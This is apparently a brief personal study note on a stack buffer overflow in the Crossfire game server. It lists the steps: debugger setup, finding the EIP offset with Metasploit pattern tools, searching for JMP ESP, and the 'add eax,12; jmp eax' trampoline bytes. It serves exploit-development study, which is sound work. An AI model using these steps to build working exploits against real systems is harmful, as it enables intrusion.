## Goals
* EIP => JMP ESP => ESP containing payload
* **In Crossfire: EIP => JMP ESP => EAX + 12 bytes containing payload**

## Tools
* Evans debugger: edb --run /usr/games/crossfire/bin/crossfire
* Click RUN twice to run
![image](https://user-images.githubusercontent.com/55306768/69902054-cf8a9780-13bb-11ea-9285-e3ee8ab32705.png)

## Crash the program with payloads
* Depends on program

## Control the EIP
* /usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 4379
* /usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -l 4379 -q 46367046

## Finding JMP ESP
* Run the attacking payload
* EDB > Plugín > OpCodeSearcher > Opcode Search > ESP -> EIP
![image](https://user-images.githubusercontent.com/55306768/70059691-cbf14d80-1613-11ea-97e5-aa98652a22b7.png)

## Need to jump 12 characters in EAX (for crossfire application)
* /usr/share/metasploit-framework/tools/exploit/nasm_shell.rb
* nasm > add eax,12
* 00000000 83C00C add eax,byte +0xc
* nasm > jmp eax
* 00000000 FFE0 jmp eax

Hence need \x83\xc0\x0c\xff\xe0 in payload to jump 12 characters.

